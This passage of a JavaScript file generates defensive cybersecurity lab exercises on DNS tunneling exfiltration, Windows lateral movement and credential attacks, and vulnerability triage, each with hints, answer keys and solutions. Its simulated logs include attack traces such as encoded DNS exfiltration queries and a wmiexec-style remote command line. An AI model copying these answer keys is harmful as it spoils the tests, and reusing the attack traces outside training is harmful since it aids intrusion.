    { org: 'Woodgrove Retail', src: '10.31.6.14', dom: 'pos-metrics.xyz', type: 'TXT', n: 13 },
    { org: 'Wide World Importers', src: '10.90.4.33', dom: 'ship-track.top', type: 'AAAA', n: 10 },
    { org: 'Trey Research', src: '10.55.2.61', dom: 'genome-sync.org', type: 'TXT', n: 11 },
  ];
  DNS.forEach((v, i) => {
    const r = K.rng(1300 + i);
    const normal = ['outlook.office365.com', 'www.google.com', 'update.microsoft.com', 'api.github.com', 'login.microsoftonline.com', 'cdn.jsdelivr.net', 'time.windows.com'];
    const clients = ['10.0.5.11', '10.0.5.12', '10.0.5.30', v.src];
    const ev = [];
    for (let k = 0; k < 14; k++) ev.push([9 * 3600 + Math.floor(r() * 3600), K.pick(r, clients.slice(0, 3)), K.pick(r, normal), K.pick(r, ['A', 'AAAA'])]);
    let t = 9 * 3600 + 900;
    for (let k = 0; k < v.n; k++) { ev.push([t, v.src, K.hex(r, 40 + Math.floor(r() * 16)) + '.' + K.hex(r, 8) + '.' + v.dom, v.type]); t += 2 + Math.floor(r() * 3); }
    ev.push([9 * 3600 + 120, v.src, 'teams.microsoft.com', 'A']);
    ev.sort((a, b) => a[0] - b[0]);
    const files = { 'dns.log': ev.map((e) => '01-Dec-2026 ' + K.hms(e[0]) + ' client ' + e[1] + '#' + (50000 + Math.floor(r() * 9999)) + ' query: ' + e[2] + ' IN ' + e[3]).join('\n') };
    const sinkRe = new RegExp('^echo\\s+.*local-zone:.*' + K.esc(v.dom) + '.*(always_nxdomain|refuse|redirect).*>>\\s*\\S*unbound\\S*$');
    const objectives = [
      { id: 'o1', text: 'Review dns.log for unusually long or random-looking queries.', check: { cmd: /^(grep|egrep|awk|cut|sort|cat|head)\b.*(dns\.log|\|)/ } },
      { id: 'o2', text: 'Submit the parent domain receiving the encoded subdomains.', check: { submit: K.exact(v.dom) } },
      { id: 'o3', text: 'Submit the internal client IP generating them.', check: { submit: K.exact(v.src) } },
      { id: 'o4', text: 'Submit the DNS record type used for the tunnel.', check: { submit: K.exact(v.type) } },
    ];
    const solution = ["awk '{print $6}' dns.log | sort | uniq -c | sort -nr | head", 'grep ' + v.dom + ' dns.log', 'submit ' + v.dom, 'submit ' + v.src, 'submit ' + v.type];
    if (i >= 3) {
      objectives.push({ id: 'o5', text: 'Submit how many tunnel queries are in the log.', check: { submit: new RegExp('^' + v.n + '$') } });
      solution.push('grep -c ' + v.dom + ' dns.log', 'submit ' + v.n);
    }
    objectives.push({ id: 'o6', text: 'Sinkhole the domain on the internal resolver (append an unbound local-zone always_nxdomain entry).', check: { cmd: sinkRe } });
    solution.push('echo \'local-zone: "' + v.dom + '." always_nxdomain\' >> /etc/unbound/unbound.conf.d/blocklist.conf');
    const rem = K.choice('r1', 'What prevents DNS tunneling from bypassing egress controls in the future?', 'Force all clients to use internal resolvers (block outbound 53/853/DoH to the internet) and inspect queries with DNS security analytics for entropy/length anomalies', ['Allow every host to use any public DNS resolver', 'Increase DNS TTLs to one week', 'Disable DNSSEC validation'], 'Tunnels encode data in query names and records. Centralizing DNS through monitored resolvers, blocking direct external DNS/DoH, and alerting on high-entropy, high-volume subdomains detects and stops it. DNSSEC protects integrity of answers, not exfiltration.', (i + 1) % 4);
    objectives.push({ id: 'or', text: 'Choose the preventive control in the Remediation panel.', check: { choice: 'r1' } });
    solution.push('rem:r1:' + rem.correct);
    K.add({
      title: 'DNS Tunneling: Exfil via ' + v.dom,
      domain: 4, difficulty: K.diff(i), estMinutes: 12 + (i % 3) * 3,
      tags: ['dns', 'exfiltration', 'awk', 'sinkhole'],
      scenario: v.org + ': the DLP team sees no large uploads, yet a sensitive file appeared on a paste site. The internal resolver query log for the morning has been staged. Look for data encoded in DNS queries, identify the source host and tunnel domain, and sinkhole it.',
      topology: '  clients ──udp/53──> resolver01 (unbound, logs to dns.log) ──> Internet\n  Suspected exfil window: 09:00–10:00',
      prompt: 'root@resolver01:/var/log/unbound#',
      files,
      commands: [{ match: sinkRe, output: '' }, { match: /^(unbound-control\s+reload|systemctl\s+restart\s+unbound)$/, output: 'ok' }, { match: /^ls(\s+-\S+)*\s*$/, output: K.lsOut(files) }],
      objectives,
      remediation: [rem],
      hints: ["awk '{print $6}' dns.log | sort | uniq -c | sort -nr | head   (field 6 is the query name)", 'Look for long hex labels under one parent domain; grep that domain to see the client and record type.', 'Answers: ' + v.dom + ', ' + v.src + ', ' + v.type + '. Sinkhole: echo \'local-zone: "' + v.dom + '." always_nxdomain\' >> /etc/unbound/unbound.conf.d/blocklist.conf'],
      solution,
      debrief: 'High-entropy subdomains to a single parent domain, from one client, at a steady rate = DNS tunneling. Exam tie-ins: data exfiltration techniques, DNS filtering/sinkholing, network indicators and egress control.',
    });
  });

  /* ----------------------------------------------------------------------
     E. LATERAL MOVEMENT & CREDENTIAL ATTACKS (Windows Security log)
     ---------------------------------------------------------------------- */
  const LAT = [
    { org: 'Northwind Health', tech: 'Pass-the-hash', ans: /^(pass[- ]the[- ]hash|pth)$/i, ansText: 'pass-the-hash', ws: 'NW-WS-117', acct: 'svc_backup', key: '4624',
      events: (ws, a) => ['4624 LogonType=3 AuthPackage=NTLM TargetUserName=' + a + ' WorkstationName=' + ws + ' TargetHost=NW-FS01', '4624 LogonType=3 AuthPackage=NTLM TargetUserName=' + a + ' WorkstationName=' + ws + ' TargetHost=NW-SQL02', '4624 LogonType=3 AuthPackage=NTLM TargetUserName=' + a + ' WorkstationName=' + ws + ' TargetHost=NW-EHR01', '4624 LogonType=3 AuthPackage=NTLM TargetUserName=' + a + ' WorkstationName=' + ws + ' TargetHost=NW-PACS01'], fix: 'Enable Credential Guard, add privileged accounts to Protected Users, use LAPS for unique local admin passwords and restrict NTLM' },
    { org: 'Contoso Logistics', tech: 'PsExec remote service execution', ans: /^(psexec|remote service( execution| creation)?|service execution)$/i, ansText: 'PsExec', ws: 'CL-IT-09', acct: 'it.admin2', key: '7045',
      events: (ws, a) => ['4624 LogonType=3 AuthPackage=Kerberos TargetUserName=' + a + ' WorkstationName=' + ws + ' TargetHost=CL-WMS02', '7045 ServiceName=PSEXESVC ImagePath=%SystemRoot%\\PSEXESVC.exe AccountName=LocalSystem TargetHost=CL-WMS02', '4688 NewProcessName=C:\\Windows\\System32\\cmd.exe ParentProcessName=C:\\Windows\\PSEXESVC.exe TargetHost=CL-WMS02'], fix: 'Restrict admin shares and remote service creation to jump hosts, use tiered admin accounts, and alert on PSEXESVC service installs' },
    { org: 'Fabrikam Bank', tech: 'RDP lateral movement', ans: /^(rdp|remote desktop)( lateral movement)?$/i, ansText: 'RDP', ws: 'FB-HD-03', acct: 'helpdesk7', key: '4624',
      events: (ws, a) => ['4624 LogonType=10 TargetUserName=' + a + ' WorkstationName=' + ws + ' IpAddress=10.50.3.33 TargetHost=FB-SWIFT01', '1149 RemoteConnectionManager User=' + a + ' SourceIP=10.50.3.33 TargetHost=FB-SWIFT01', '4624 LogonType=10 TargetUserName=' + a + ' WorkstationName=' + ws + ' IpAddress=10.50.3.33 TargetHost=FB-CORE-DB'], fix: 'Allow RDP to sensitive servers only from PAW/jump hosts with MFA and just-in-time access; help-desk accounts should not reach payment systems' },
    { org: 'Tailspin Toys', tech: 'WMI remote execution', ans: /^(wmi|windows management instrumentation)( remote execution)?$/i, ansText: 'WMI', ws: 'TT-DEV-14', acct: 'dev.ops', key: '4688',
      events: (ws, a) => ['4624 LogonType=3 TargetUserName=' + a + ' WorkstationName=' + ws + ' TargetHost=TT-SHOP-DB', '4688 NewProcessName=C:\\Windows\\System32\\cmd.exe ParentProcessName=C:\\Windows\\System32\\wbem\\WmiPrvSE.exe CommandLine="cmd /q /c whoami > \\\\127.0.0.1\\ADMIN$\\__1701 2>&1" TargetHost=TT-SHOP-DB'], fix: 'Limit remote WMI/DCOM to management servers via firewall rules, use least-privilege admin groups, and alert on WmiPrvSE spawning shells' },
    { org: 'Adatum Energy', tech: 'Kerberoasting', ans: /^kerberoast(ing)?$/i, ansText: 'Kerberoasting', ws: 'AE-ENG-40', acct: 'r.mueller', key: '4769',
      events: (ws, a) => ['4769 ServiceName=MSSQLSvc/hist-db TicketEncryptionType=0x17 AccountName=' + a + ' ClientAddress=' + ws, '4769 ServiceName=HTTP/scada-web TicketEncryptionType=0x17 AccountName=' + a + ' ClientAddress=' + ws, '4769 ServiceName=svc_patch TicketEncryptionType=0x17 AccountName=' + a + ' ClientAddress=' + ws, '4769 ServiceName=CIFS/files01 TicketEncryptionType=0x17 AccountName=' + a + ' ClientAddress=' + ws], fix: 'Use gMSA or 25+ character random passwords for service accounts, enforce AES-only Kerberos, and alert on bursts of RC4 (0x17) service tickets' },
    { org: 'Litware Labs', tech: 'AS-REP roasting', ans: /^as-?rep roast(ing)?$/i, ansText: 'AS-REP roasting', ws: 'LW-INT-02', acct: 'intern04', key: '4768',
      events: (ws, a) => ['4768 TargetUserName=legacy_app PreAuthType=0 TicketEncryptionType=0x17 IpAddress=' + ws + ' RequestedBy=' + a, '4768 TargetUserName=old_scanner PreAuthType=0 TicketEncryptionType=0x17 IpAddress=' + ws + ' RequestedBy=' + a], fix: 'Enable Kerberos pre-authentication on every account (remove "Do not require Kerberos preauthentication") and rotate those passwords' },
    { org: 'Proseware Insurance', tech: 'DCSync', ans: /^dc-?sync$/i, ansText: 'DCSync', ws: 'PI-WS-221', acct: 'svc_reporting', key: '4662',
      events: (ws, a) => ['4662 ObjectServer=DS Properties={1131f6aa-9c07-11d1-f79f-00c04fc2dcd2} (DS-Replication-Get-Changes) SubjectUserName=' + a + ' ClientWorkstation=' + ws, '4662 ObjectServer=DS Properties={1131f6ad-9c07-11d1-f79f-00c04fc2dcd2} (DS-Replication-Get-Changes-All) SubjectUserName=' + a + ' ClientWorkstation=' + ws], fix: 'Remove replication rights from non-DC accounts, alert on 4662 replication GUIDs from non-DC sources, then reset krbtgt twice and all privileged passwords' },
    { org: 'Woodgrove Retail', tech: 'Remote scheduled task', ans: /^(remote )?scheduled task( creation)?$/i, ansText: 'Scheduled task', ws: 'WG-HQ-55', acct: 'pos.admin', key: '4698',
      events: (ws, a) => ['4624 LogonType=3 TargetUserName=' + a + ' WorkstationName=' + ws + ' TargetHost=WG-POS-HUB', '4698 TaskName=\\Microsoft\\Windows\\PosUpdate SubjectUserName=' + a + ' Command=C:\\ProgramData\\pu.exe TargetHost=WG-POS-HUB'], fix: 'Restrict who can create tasks remotely, monitor 4698 on servers, and use application allow-listing on POS infrastructure' },
    { org: 'Wide World Importers', tech: 'Password spraying against the DC', ans: /^(password[- ]?)?spray(ing)?$/i, ansText: 'Password spraying', ws: 'WWI-KIOSK-01', acct: 'l.moreno', key: '4771',
      events: (ws, a) => ['4771 TargetUserName=a.silva FailureCode=0x18 IpAddress=' + ws, '4771 TargetUserName=b.chen FailureCode=0x18 IpAddress=' + ws, '4771 TargetUserName=c.obi FailureCode=0x18 IpAddress=' + ws, '4771 TargetUserName=d.roy FailureCode=0x18 IpAddress=' + ws, '4768 TargetUserName=' + a + ' Status=0x0 IpAddress=' + ws + ' (success)'], fix: 'Require MFA, block common passwords with a banned-password list, and alert on many 4771 failures across different users from one source' },
    { org: 'Trey Research', tech: 'Golden ticket', ans: /^golden ticket$/i, ansText: 'Golden ticket', ws: 'TR-LAB-12', acct: 'Administrator', key: '4769',
      events: (ws, a) => ['4769 ServiceName=CIFS/tr-dc01 AccountName=' + a + ' ClientAddress=' + ws + ' TicketOptions=0x40810000 (no preceding 4768 TGT request on any DC)', '4624 LogonType=3 TargetUserName=' + a + ' WorkstationName=' + ws + ' TicketLifetime=10y (forged; domain policy max is 10h)'], fix: 'Reset the krbtgt password twice (with replication in between), investigate how krbtgt was obtained, and monitor for TGS requests without matching TGTs' },
  ];
  LAT.forEach((v, i) => {
    const r = K.rng(1500 + i);
    const noise = ['4624 LogonType=2 TargetUserName=j.doe WorkstationName=WS-001', '4634 Logoff TargetUserName=svc_monitor', '4624 LogonType=5 TargetUserName=SYSTEM', '4672 SpecialPrivileges TargetUserName=da.admin WorkstationName=PAW-01', '4625 LogonType=2 TargetUserName=k.lee Status=0xC000006A'];
    const ev = [];
    for (let k = 0; k < 7; k++) ev.push([10 * 3600 + Math.floor(r() * 7200), K.pick(r, noise)]);
    v.events(v.ws, v.acct).forEach((e, k) => ev.push([11 * 3600 + 5 * 60 + k * 17, e]));
    ev.sort((a, b) => a[0] - b[0]);
    const files = { 'security_events.txt': ev.map((e) => '2026-12-01 ' + K.hms(e[0]) + ' EventID=' + e[1]).join('\n') };
    const objectives = [
      { id: 'o1', text: 'Filter the export for EventID ' + v.key + ' with findstr (or grep).', check: { cmd: new RegExp('^(findstr|grep|select-string)\\b.*' + v.key, 'i') } },
      { id: 'o2', text: 'Submit the source workstation/host the activity came from.', check: { submit: K.exact(v.ws) } },
      { id: 'o3', text: 'Submit the account being abused.', check: { submit: K.exact(v.acct) } },
      { id: 'o4', text: 'Submit the technique name.', check: { submit: v.ans } },
    ];
    const solution = ['findstr ' + v.key + ' security_events.txt', 'submit ' + v.ws, 'submit ' + v.acct, 'submit ' + v.ansText];
    const rem = K.choice('r1', 'Which mitigation best addresses ' + v.ansText + '?', v.fix, ['Disable Windows event logging to improve DC performance', 'Rename the Administrator account', 'Increase the screen-lock timeout to 30 minutes'], 'Mitigations target the mechanism: credential protection, least privilege/tiering, Kerberos hardening and specific detections on the event IDs you just used.', (i + 2) % 4);
    objectives.push({ id: 'or', text: 'Choose the mitigation in the Remediation panel.', check: { choice: 'r1' } });
    solution.push('rem:r1:' + rem.correct);
    K.add({
      title: 'Event Log Hunt: ' + v.tech + ' at ' + v.org,
      domain: 4, difficulty: K.diff(i), estMinutes: 12 + (i % 3) * 4,
      tags: ['Windows events', 'Active Directory', 'lateral movement', 'EventID ' + v.key],
      scenario: v.org + ': the SOC correlated suspicious authentication from ' + v.ws + '. The relevant Windows Security (and Sysmon/TerminalServices) events were exported to security_events.txt. Identify the technique, the source and the abused account, then choose the mitigation.',
      topology: '  ' + v.ws + ' ──SMB/RPC/Kerberos──> servers & domain controllers\n  Logs: DCs + member servers → SIEM → security_events.txt',
      prompt: 'C:\\IR\\lateral>',
      files,
      commands: [{ match: /^(dir|ls)(\s+.*)?$/i, output: K.lsOut(files) }],
      objectives,
      remediation: [rem],
      hints: ['findstr ' + v.key + ' security_events.txt', 'Key event IDs: 4624 type 3/10 (network/RDP logon), 4769 (service ticket, 0x17 = RC4), 4768 (TGT, PreAuthType 0), 4662 (replication GUIDs), 4698 (task), 7045 (service), 4771 (Kerberos pre-auth failure).', 'Answers: ' + v.ws + ', ' + v.acct + ', ' + v.ansText + '.'],
      solution,
      debrief: 'Technique: ' + v.ansText + '. Exam tie-ins: indicators of lateral movement and credential attacks in Windows logs, Kerberos/NTLM weaknesses, privileged access management and SIEM correlation.',
    });
  });

  /* ----------------------------------------------------------------------
     F. VULNERABILITY SCAN TRIAGE
     ---------------------------------------------------------------------- */
  const VULN = [
    { org: 'Northwind Health', rows: [['ehr-app', 'internal', 'CVE-2024-6387', 8.1, 'no'], ['portal', 'internet', 'CVE-2023-46604', 9.8, 'yes'], ['pacs-01', 'internal', 'CVE-2024-3400', 10.0, 'no'], ['print-02', 'internal', 'CVE-2022-21999', 7.8, 'yes']], first: 'portal', fp: ['ehr-app', 'openssh-server 1:9.6p1-3ubuntu13.4 (vendor backport fixes CVE-2024-6387)'] },
    { org: 'Contoso Logistics', rows: [['wms-01', 'internal', 'CVE-2021-44228', 10.0, 'yes'], ['track-web', 'internet', 'CVE-2024-4577', 9.8, 'yes'], ['ftp-02', 'internal', 'CVE-2023-38408', 9.8, 'no'], ['nas-01', 'internal', 'CVE-2024-21762', 9.6, 'no']], first: 'track-web', fp: ['ftp-02', 'openssh-client 1:8.9p1-3ubuntu0.4 (patched; agent forwarding disabled)'] },
    { org: 'Fabrikam Bank', rows: [['vpn-edge', 'internet', 'CVE-2024-21762', 9.6, 'yes'], ['core-db', 'internal', 'CVE-2024-21413', 9.8, 'no'], ['hr-app', 'internal', 'CVE-2023-34362', 9.8, 'yes'], ['web-cms', 'internet', 'CVE-2024-1086', 7.8, 'yes']], first: 'vpn-edge', fp: ['core-db', 'Outlook not installed on database server (detection based on shared DLL version)'] },
    { org: 'Tailspin Toys', rows: [['shop-web', 'internet', 'CVE-2023-50164', 9.8, 'yes'], ['build-01', 'internal', 'CVE-2024-3094', 10.0, 'no'], ['erp', 'internal', 'CVE-2023-22515', 10.0, 'yes'], ['mail', 'internet', 'CVE-2023-42793', 9.8, 'no']], first: 'shop-web', fp: ['build-01', 'xz-utils 5.4.5 (backdoored versions are 5.6.0/5.6.1 only)'] },
    { org: 'Adatum Energy', rows: [['hist-web', 'internet', 'CVE-2023-4966', 9.4, 'yes'], ['scada-hmi', 'ot-isolated', 'CVE-2022-26134', 9.8, 'yes'], ['ad-dc01', 'internal', 'CVE-2020-1472', 10.0, 'yes'], ['dev-vm', 'internal', 'CVE-2024-6387', 8.1, 'no']], first: 'hist-web', fp: ['dev-vm', 'openssh-server 9.8p1 (fixed upstream)'] },
    { org: 'Litware Labs', rows: [['git01', 'internet', 'CVE-2023-7028', 10.0, 'yes'], ['ci-runner', 'internal', 'CVE-2024-23897', 9.8, 'yes'], ['wiki', 'internal', 'CVE-2023-22518', 9.1, 'yes'], ['lab-vm', 'internal', 'CVE-2021-3156', 7.8, 'no']], first: 'git01', fp: ['lab-vm', 'sudo 1.9.15p5 (fixed since 1.9.5p2)'] },
    { org: 'Proseware Insurance', rows: [['claims-portal', 'internet', 'CVE-2023-34362', 9.8, 'yes'], ['mft-int', 'internal', 'CVE-2024-5806', 9.1, 'yes'], ['dc02', 'internal', 'CVE-2022-26923', 8.8, 'no'], ['kiosk', 'internal', 'CVE-2017-0144', 8.1, 'yes']], first: 'claims-portal', fp: ['dc02', 'KB5014754 installed (Certifried fix)'] },
    { org: 'Woodgrove Retail', rows: [['pos-hub', 'internal', 'CVE-2024-38063', 9.8, 'no'], ['ecom', 'internet', 'CVE-2024-4577', 9.8, 'yes'], ['wifi-ctrl', 'internal', 'CVE-2023-20198', 10.0, 'yes'], ['nas-02', 'internal', 'CVE-2024-27198', 9.8, 'no']], first: 'ecom', fp: ['pos-hub', 'IPv6 disabled on all interfaces; KB5041578 installed'] },
    { org: 'Wide World Importers', rows: [['edi-gw', 'internet', 'CVE-2024-5806', 9.1, 'yes'], ['erp-app', 'internal', 'CVE-2023-22527', 10.0, 'yes'], ['fs01', 'internal', 'CVE-2017-0144', 8.1, 'yes'], ['mon01', 'internal', 'CVE-2024-6387', 8.1, 'no']], first: 'edi-gw', fp: ['mon01', 'openssh-server 9.2p1-2+deb12u3 (Debian backport fix)'] },
    { org: 'Trey Research', rows: [['lims-web', 'internet', 'CVE-2024-24919', 8.6, 'yes'], ['seq-ctrl', 'ot-isolated', 'CVE-2024-3400', 10.0, 'yes'], ['dc01', 'internal', 'CVE-2020-1472', 10.0, 'yes'], ['stats', 'internal', 'CVE-2023-38545', 9.8, 'no']], first: 'lims-web', fp: ['stats', 'curl 8.4.0 (fixed in 8.4.0)'] },
  ];
  VULN.forEach((v, i) => {
    const csv = 'host,exposure,cve,cvss,cisa_kev\n' + v.rows.map((r) => r.join(',')).join('\n');
    const firstRow = v.rows.find((r) => r[0] === v.first);
    const files = { 'scan_results.csv': csv, 'policy.txt': 'Patch SLA: Internet-facing + CISA KEV = 48h, then other KEV = 7d, other critical = 30d.\nPriority = exposure + known exploitation first, CVSS second.' };
    const fpRow = v.rows.find((r) => r[0] === v.fp[0]);
    const objectives = [
      { id: 'o1', text: 'Sort scan_results.csv by CVSS (column 4), highest first.', check: { cmd: /^sort\b(?=.*-t\s*,)(?=.*-k\s*4)(?=.*(-[a-z]*n[a-z]*r|-[a-z]*r[a-z]*n|-n\s+-r|-r\s+-n)).*scan_results\.csv/ } },
      { id: 'o2', text: 'Apply policy.txt and submit the host that must be patched first.', check: { submit: K.exact(v.first) } },
      { id: 'o3', text: 'Submit the CVE on that host.', check: { submit: K.exact(firstRow[2]) } },
      { id: 'o4', text: 'Verify the finding on ' + v.fp[0] + ' with a credentialed package check (dpkg -l / rpm -q / Get-HotFix).', check: { cmd: new RegExp('^(dpkg\\s+-l|rpm\\s+-q|Get-HotFix|apt\\s+list\\s+--installed|ssh)\\b.*' + K.esc(v.fp[0])) } },
      { id: 'o5', text: 'Submit the CVE that is a false positive.', check: { submit: K.exact(fpRow[2]) } },
    ];
    const solution = ['sort -t, -k4 -nr scan_results.csv', 'cat policy.txt', 'submit ' + v.first, 'submit ' + firstRow[2], 'ssh ' + v.fp[0] + ' dpkg -l', 'submit ' + fpRow[2]];
    const rem = K.choice('r1', 'The vendor patch for ' + v.first + ' needs a maintenance window 5 days out. What do you do meanwhile?', 'Apply compensating controls now (WAF/virtual patch or restrict access, increase monitoring), document the exception with an owner and deadline, and patch at the window', ['Nothing until the patch window; risk is accepted automatically', 'Turn off the vulnerability scanner for that host', 'Downgrade the CVSS score in the report'], 'When a patch cannot be applied within SLA, compensating controls reduce exposure and a documented exception tracks residual risk. Hiding or rescoring findings falsifies risk.', i % 4);
    objectives.push({ id: 'or', text: 'Choose the interim action in the Remediation panel.', check: { choice: 'r1' } });
    solution.push('rem:r1:' + rem.correct);
    K.add({
      title: 'Vuln Triage: Prioritize ' + v.org + '\'s Critical Findings',
      domain: 4, difficulty: K.diff(i), estMinutes: 12 + (i % 3) * 3,
      tags: ['vulnerability management', 'CVSS', 'KEV', 'false positive', 'sort'],
      scenario: v.org + ' ran its monthly authenticated + unauthenticated scan. Four critical findings came back and the patch team can only take one emergency change today. Prioritize using the policy (exposure and known exploitation before raw CVSS), and validate a suspected false positive.',
      topology: '  scanner ──> internet-facing DMZ + internal VLANs (+ isolated OT where noted)\n  Input: scan_results.csv, policy.txt',
      prompt: 'analyst@vm-console:~/scans$',
      files,
      commands: [
        { match: new RegExp('^(dpkg\\s+-l|rpm\\s+-q|Get-HotFix|apt\\s+list\\s+--installed|ssh)\\b.*' + K.esc(v.fp[0])), output: v.fp[0] + ': ' + v.fp[1] + '\n→ installed version is NOT vulnerable; scanner matched on banner/version string only.' },
        { match: /^ls(\s+-\S+)*\s*$/, output: K.lsOut(files) },
      ],
      objectives,
      remediation: [rem],
      hints: ['sort -t, -k4 -nr scan_results.csv  then  cat policy.txt', 'Internet-facing AND in CISA KEV beats a higher CVSS on an internal or isolated host.', 'Answers: ' + v.first + ' (' + firstRow[2] + '). False positive: ' + fpRow[2] + ' — check with: ssh ' + v.fp[0] + ' dpkg -l'],
      solution,
      debrief: 'Risk-based prioritization: exposure + active exploitation (KEV) first, CVSS second; validate with credentialed checks to remove false positives. Exam tie-ins: vulnerability management lifecycle, CVSS, CVE, false positives/negatives, compensating controls and exceptions.',
    });
  });
})();
